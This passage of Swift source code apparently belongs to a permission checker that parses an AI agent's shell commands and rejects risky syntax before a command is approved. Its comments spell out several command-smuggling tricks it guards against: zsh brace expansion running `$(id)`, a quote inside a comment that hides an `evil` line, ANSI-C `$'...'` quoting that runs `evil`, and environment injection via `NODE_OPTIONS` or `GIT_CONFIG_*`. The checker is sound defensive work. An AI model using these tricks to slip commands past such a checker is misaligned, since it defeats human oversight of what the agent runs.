            let t = current.trimmingCharacters(in: .whitespaces)
            if !t.isEmpty { segments.append(t) }
            current = ""
        }
        while i < chars.count {
            let c = chars[i]
            let next: Character? = i + 1 < chars.count ? chars[i + 1] : nil
            if let q = quote {
                if c == "\\", q == "\"", let n = next { current.append(c); current.append(n); i += 2; continue }
                // `${` too: commands run under zsh, where `"${(e):-\$(id)}"` evaluates its
                // value (and bash has `${x@P}`), so a brace expansion is not text.
                if q == "\"" && (c == "`" || (c == "$" && (next == "(" || next == "{"))) { return nil }
                if c == q { quote = nil }
                current.append(c); i += 1; continue
            }
            switch c {
            case "\\":
                if let n = next { current.append(c); current.append(n); i += 2; continue }
                return nil
            case "'", "\"":
                quote = c; current.append(c)
            case "`": return nil
            case "#":
                // A comment: the shell ignores the rest of the line, but a quote inside
                // it would open a "string" here that swallows the real commands on the
                // lines below (`echo hi # '` LF `evil` LF `#'` is `echo` and `evil`).
                let atWordStart = current.isEmpty || current.last.map { $0 == " " || $0 == "\t" } == true
                if atWordStart { return nil }
                current.append(c)
            case "$":
                // `$'...'` / `$"..."`: ANSI-C quoting lets `\'` sit inside the
                // quotes for bash while this scanner (where a backslash is literal
                // in single quotes) sees the quote close, so `echo $'\'' ; evil ;
                // echo \'` reads here as ONE echo and runs `evil`.
                if next == "(" || next == "{" || next == "'" || next == "\"" { return nil }
                current.append(c)
            case "(", ")", "{", "}":
                return nil
            case "<":
                if next == "(" || next == "<" { return nil }
                current.append(c)
            case ">":
                if next == "(" { return nil }
                var j = i + 1
                if j < chars.count, chars[j] == ">" { j += 1 }
                if j < chars.count, chars[j] == "&" {
                    // `>&2`, `2>&1`
                    j += 1
                    guard j < chars.count, chars[j].isNumber else { return nil }
                    current.append(contentsOf: chars[i..<(j + 1)]); i = j + 1; continue
                }
                while j < chars.count, chars[j] == " " { j += 1 }
                let target = String(chars[j...].prefix(9))
                guard target == "/dev/null" else { return nil }
                current.append(contentsOf: chars[i..<(j + 9)]); i = j + 9; continue
            case ";", "\n", "|":
                if c == "|", next == "|" { i += 1 }
                flush()
            case "&":
                if next == "&" { i += 1; flush() }
                else if i > 0, chars[i - 1] == ">" || chars[i - 1] == "<" { current.append(c) }
                else { flush() }
            default:
                current.append(c)
            }
            i += 1
        }
        guard quote == nil else { return nil }
        flush()
        return segments.isEmpty ? [command.trimmingCharacters(in: .whitespacesAndNewlines)] : segments
    }

    /// The program a simple command runs: the first word after `VAR=value` assignments and `env`,
    /// read the way the shell reads it (quotes and backslashes honoured, so `X=a\ ls sh p.sh` is
    /// `sh`, not `ls`).
    private static func shellBinary(_ command: String) -> String {
        guard let words = ShellWords.split(command) else {
            return ((command.components(separatedBy: .whitespaces).first ?? command) as NSString).lastPathComponent
        }
        var i = 0
        while i < words.count {
            let t = words[i].text
            if t == "env" { i += 1; continue }
            if t.range(of: #"^[A-Za-z_][A-Za-z0-9_]*="#, options: .regularExpression) != nil { i += 1; continue }
            break
        }
        guard i < words.count else { return "" }
        return (words[i].text as NSString).lastPathComponent
    }

    /// A `VAR=value` (or `env`) prefix: the program runs with an environment the agent chose
    /// (`NODE_OPTIONS=--require=x`, `GIT_CONFIG_*`), so it is never promoted on the binary name alone.
    private static func hasAssignmentPrefix(_ command: String) -> Bool {
        guard let first = ShellWords.split(command)?.first?.text else { return true }
        return first == "env" || first.range(of: #"^[A-Za-z_][A-Za-z0-9_]*="#, options: .regularExpression) != nil
    }

    private static func matchesAny(_ text: String, patterns: [NSRegularExpression]) -> Bool {
        let range = NSRange(text.startIndex..., in: text)
        return patterns.contains { $0.firstMatch(in: text, options: [], range: range) != nil }
    }

    private static func compile(_ patterns: [String]) -> [NSRegularExpression] {
        patterns.compactMap { try? NSRegularExpression(pattern: $0, options: [.caseInsensitive]) }
    }
}
